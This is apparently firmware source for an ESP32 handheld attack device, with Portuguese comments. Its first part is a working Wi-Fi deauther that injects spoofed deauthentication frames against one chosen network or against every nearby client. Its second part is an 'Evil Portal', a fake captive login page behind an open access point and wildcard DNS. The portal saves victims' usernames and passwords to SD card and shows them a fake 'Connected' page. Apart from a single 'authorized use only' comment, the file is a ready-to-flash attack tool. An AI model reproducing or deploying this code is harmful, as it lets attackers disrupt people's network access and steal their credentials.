#include "scrbtm.h"

// ==================== DEAUTHER (sniffer-based, targeted) ====================
//
// Obs: override de 'ieee80211_raw_frame_sanity_check' (necessario no core 2.x)
// TODO:(condicional por versao)

// ---- Estruturas 802.11 ----
typedef struct {
  uint8_t frame_control[2];
  uint8_t duration[2];
  uint8_t dest[6];
  uint8_t src[6];
  uint8_t bssid[6];
  uint8_t fragment_sequence[2];
} __attribute__((packed)) mac_hdr_t;

typedef struct {
  mac_hdr_t hdr;
  uint8_t payload[0];
} wifi_packet_t;

typedef struct {
  uint8_t frame_control[2];  // 0xC0 0x00 = deauth
  uint8_t duration[2];
  uint8_t station[6];        // addr1: destino (a estacao/cliente)
  uint8_t sender[6];         // addr2: origem (o AP, spoofado)
  uint8_t access_point[6];   // addr3: BSSID
  uint8_t fragment_sequence[2];
  uint16_t reason;
} __attribute__((packed)) deauth_frame_t;

#define DEAUTH_TYPE_SINGLE     0
#define DEAUTH_TYPE_ALL        1
#define NUM_FRAMES_PER_DEAUTH  5
#define DEAUTH_AP_SSID "ScaryRF"
#define DEAUTH_AP_PASS "scary1234"

// Quadro pre-montado (frame_control = deauth; o resto e preenchido em runtime)
deauth_frame_t deauth_frame = {
  { 0xC0, 0x00 }, { 0x00, 0x00 },
  { 0, 0, 0, 0, 0, 0 }, { 0, 0, 0, 0, 0, 0 }, { 0, 0, 0, 0, 0, 0 },
  { 0x00, 0x00 }, 0x0001
};

int deauth_type = DEAUTH_TYPE_SINGLE;
volatile int eliminated_stations = 0;

const wifi_promiscuous_filter_t deauthFilt = {
  WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA
};

// Callback do sniffer: ao ver trafego do alvo, monta e dispara o deauth.
IRAM_ATTR void deauthSniffer(void *buf, wifi_promiscuous_pkt_type_t type) {
  const wifi_promiscuous_pkt_t *raw = (wifi_promiscuous_pkt_t *)buf;
  if (raw->rx_ctrl.sig_len < sizeof(mac_hdr_t)) return; // pacote curto demais
  const wifi_packet_t *packet = (wifi_packet_t *)raw->payload;
  const mac_hdr_t *mac = &packet->hdr;

  if (deauth_type == DEAUTH_TYPE_SINGLE) {
    // Pacotes destinados ao AP alvo -> deauth do cliente que falou com ele.
    if (memcmp(mac->dest, deauth_frame.sender, 6) == 0) {
      memcpy(deauth_frame.station, mac->src, 6);
      for (int i = 0; i < NUM_FRAMES_PER_DEAUTH; i++)
        esp_wifi_80211_tx(WIFI_IF_AP, &deauth_frame, sizeof(deauth_frame), false);
      eliminated_stations++;
    }
  } else {
    // ALL: qualquer estacao falando com qualquer AP (dest == bssid, nao broadcast)
    if ((memcmp(mac->dest, mac->bssid, 6) == 0) &&
        (memcmp(mac->dest, "\xFF\xFF\xFF\xFF\xFF\xFF", 6) != 0)) {
      memcpy(deauth_frame.station, mac->src, 6);
      memcpy(deauth_frame.access_point, mac->dest, 6);
      memcpy(deauth_frame.sender, mac->dest, 6);
      for (int i = 0; i < NUM_FRAMES_PER_DEAUTH; i++)
        esp_wifi_80211_tx(WIFI_IF_STA, &deauth_frame, sizeof(deauth_frame), false);
      eliminated_stations++;
    }
  }
}

void startDeauth(int wifi_number, int attack_type, uint16_t reason) {
  eliminated_stations = 0;
  deauth_type = attack_type;
  deauth_frame.reason = reason;

  if (deauth_type == DEAUTH_TYPE_SINGLE) {
    // softAP no canal do alvo: deixa o radio no canal certo e habilita o IF_AP p/ TX
    WiFi.softAP(DEAUTH_AP_SSID, DEAUTH_AP_PASS, WiFi.channel(wifi_number), 1); // hidden
    memcpy(deauth_frame.access_point, WiFi.BSSID(wifi_number), 6);
    memcpy(deauth_frame.sender, WiFi.BSSID(wifi_number), 6);
  } else {
    WiFi.softAPdisconnect();
    WiFi.mode(WIFI_MODE_STA);
  }

  esp_wifi_set_promiscuous(true);
  esp_wifi_set_promiscuous_filter(&deauthFilt);
  esp_wifi_set_promiscuous_rx_cb(&deauthSniffer);
}

void stopDeauth() {
  esp_wifi_set_promiscuous(false);
}

// ==================== UI ====================
void Deauther() {
  static const CmdEntry selCmds[] = {
    { CMD_OK, "Atk" }, { CMD_RIGHT, "All" }, { CMD_DOWN, "Nav" }, { CMD_LEFT, "Back" }
  };
  static const CmdEntry atkCmds[] = { { CMD_LEFT, "Stop" } };

  // CRITICO: o RCSwitch deixa uma ISR na GPIO 4 (RX) desde o boot, e ela e
  // codigo em FLASH. Ao iniciar o WiFi o cache da flash e desligado (escrita
  // na NVS); se a GPIO 4 oscilar (ruido de RF no CC1101) a ISR dispara e tenta
  // rodar da flash sem cache -> "Cache disabled..." crash. Removemos a ISR
  // e colocamos o RX em modo desconectado antes de ligar o WiFi.
  mySwitch.disableReceive();
  detachInterrupt(digitalPinToInterrupt(RX_PIN));

  // Escaneia em STA (menor pico de corrente). O AP so sobe no ataque SINGLE.
  WiFi.mode(WIFI_STA);

  // ---- Scan ----
  u8g2.clearBuffer();
  u8g2.setFont(u8g2_font_6x10_tf);
  u8g2.setCursor(0, 30);
  u8g2.print("Scanning networks...");
  u8g2.sendBuffer();

  WiFi.scanDelete();
  int networkCount = WiFi.scanNetworks(false, true); // ativo, mostra ocultas
  if (networkCount <= 0) {
    showMessage("No networks found");
    delay(1200);
    WiFi.mode(WIFI_OFF);
    return;
  }

  int sel = 0;
  bool redraw = true;

  while (true) {
    if (btnLeft.isPressed()) break; // sai

    if (btnDown.isPressed()) { sel = (sel + 1) % networkCount; redraw = true; delay(150); }
    if (btnUp.isPressed())   { sel = (sel - 1 + networkCount) % networkCount; redraw = true; delay(150); }

    if (redraw) {
      redraw = false;
      u8g2.clearBuffer();
      u8g2.setFont(u8g2_font_6x10_tf);
      u8g2.setCursor(0, 12);
      u8g2.printf("Net %d/%d  Ch%d", sel + 1, networkCount, WiFi.channel(sel));
      u8g2.setCursor(0, 28);
      u8g2.print(WiFi.SSID(sel).substring(0, 20));
      drawCommandBar(selCmds, 4);
      u8g2.sendBuffer();
    }

    // OK = ataca a rede selecionada (SINGLE); RIGHT = ataca TODAS (ALL)
    bool single = btnOk.isPressed();
    bool all = btnRight.isPressed();
    if (single || all) {
      startDeauth(sel, single ? DEAUTH_TYPE_SINGLE : DEAUTH_TYPE_ALL, 1);

      // ---- Tela de ataque ----
      unsigned long lastDraw = 0;
      while (!btnLeft.isPressed()) {
        if (millis() - lastDraw > 250) {
          lastDraw = millis();
          u8g2.clearBuffer();
          u8g2.setFont(u8g2_font_6x10_tf);
          u8g2.setCursor(0, 12);
          u8g2.print(single ? "Attacking:" : "Attacking ALL");
          if (single) {
            u8g2.setCursor(0, 24);
            u8g2.print(WiFi.SSID(sel).substring(0, 20));
          }
          u8g2.setCursor(0, 38);
          u8g2.printf("Deauths: %d", eliminated_stations);
          drawCommandBar(atkCmds, 1);
          u8g2.sendBuffer();
        }
        delay(10);
      }

      // Para o ataque e volta para STA (tela de selecao)
      stopDeauth();
      WiFi.softAPdisconnect();
      WiFi.mode(WIFI_STA);
      redraw = true;
    }

    delay(10);
  }

  // ---- Cleanup ----
  stopDeauth();
  WiFi.softAPdisconnect();
  WiFi.mode(WIFI_OFF);
  showMessage("Deauther", "Stopped");
  delay(600);
}

// ==================== EVIL PORTAL (captive portal) ====================
//
// Sobe um softAP aberto, força DNS wildcard para o IP do AP (todo dominio
// aponta para nos) e serve um formulario de login fake. As credenciais
// capturadas sao gravadas em /portalog.txt no SD (se houver).
// Uso autorizado apenas — rede propria / laboratorio.

#include <WebServer.h>
#include <DNSServer.h>

#define PORTAL_SSID   "ScaryRF-Portal"
#define PORTAL_LOG    "/portalog.txt"

static WebServer portalServer(80);
static DNSServer portalDns;
static const byte DNS_PORT = 53;
static int portalCaptures = 0;
static IPAddress portalIp(192, 168, 4, 1);

static const char PORTAL_HTML[] = R"rawliteral(<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Sign in</title><style>body{font-family:sans-serif;background:#111;color:#eee;text-align:center}
.card{max-width:320px;margin:40px auto;background:#222;padding:24px;border-radius:12px}
input{width:92%;padding:10px;margin:6px 0;border-radius:6px;border:none}
button{width:100%;padding:12px;margin-top:10px;border:none;border-radius:6px;background:#0a84ff;color:#fff;font-size:16px}</style></head>
<body><div class="card"><h2>Network Login</h2><p>This network requires authentication.</p>
<form method="POST" action="/login">
<input name="user" placeholder="Username or email" autocomplete="off">
<input name="pass" type="password" placeholder="Password">
<button type="submit">Connect</button></form></div></body></html>)rawliteral";

// Pagina exibida apos o envio: finge sucesso para a vitima nao desconfiar.
static const char PORTAL_THANKS[] = R"rawliteral(<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width,initial-scale=1"></head>
<body style="font-family:sans-serif;background:#111;color:#eee;text-align:center;padding-top:60px">
<h2>Connected</h2><p>You are now signed in to the network.</p></body></html>)rawliteral";

static void portalHandleRoot() {
  portalServer.send(200, "text/html", PORTAL_HTML);
}

static void portalHandleLogin() {
  String user = portalServer.hasArg("user") ? portalServer.arg("user") : "";
  String pass = portalServer.hasArg("pass") ? portalServer.arg("pass") : "";
  portalCaptures++;

  if (sdAvailable) {
    File f = SD.open(PORTAL_LOG, FILE_WRITE);
    if (f) {
      f.printf("[%lu] user=%s pass=%s\n", millis(), user.c_str(), pass.c_str());
      f.close();
    }
  }
  Serial.printf("[portal] capture: %s / %s\n", user.c_str(), pass.c_str());
  portalServer.send(200, "text/html", PORTAL_THANKS);
}

void EvilPortal() {
  // Mesma protecao do Deauther: sem a ISR do RCSwitch ativa durante o WiFi.
  mySwitch.disableReceive();
  detachInterrupt(digitalPinToInterrupt(RX_PIN));

  static const CmdEntry cmds[] = { { CMD_LEFT, "Stop" } };

  WiFi.mode(WIFI_AP);
  WiFi.softAPConfig(portalIp, portalIp, IPAddress(255, 255, 255, 0));
  WiFi.softAP(PORTAL_SSID); // aberto: as pessoas conectam "para tentar internet"

  portalDns.start(DNS_PORT, "*", portalIp);
  portalServer.on("/", HTTP_GET, portalHandleRoot);
  portalServer.on("/login", HTTP_POST, portalHandleLogin);
  portalServer.onNotFound(portalHandleRoot); // qualquer dominio -> pagina de login
  portalServer.begin();

  unsigned long clients = 0;
  while (!btnLeft.isPressed()) {
    portalDns.processNextRequest();
    portalServer.handleClient();

    static unsigned long lastDraw = 0;
    if (millis() - lastDraw > 300) {
      lastDraw = millis();
      clients = WiFi.softAPgetStationNum();
      u8g2.clearBuffer();
      u8g2.setFont(u8g2_font_6x10_tf);
      u8g2.drawStr(0, 12, "Evil Portal");
      u8g2.setCursor(0, 26);
      u8g2.printf("SSID: %s", PORTAL_SSID);
      u8g2.setCursor(0, 40);
      u8g2.printf("Clients:%d Capt:%d", (int)clients, portalCaptures);
      drawCommandBar(cmds, 1);
      u8g2.sendBuffer();
    }
    delay(5);
  }

  portalServer.close();
  portalDns.stop();
  WiFi.softAPdisconnect(true);
  WiFi.mode(WIFI_OFF);
  mySwitch.enableReceive(RX_PIN);
  showMessage("Portal closed", sdAvailable ? "Log: " PORTAL_LOG : NULL);
  delay(900);
}
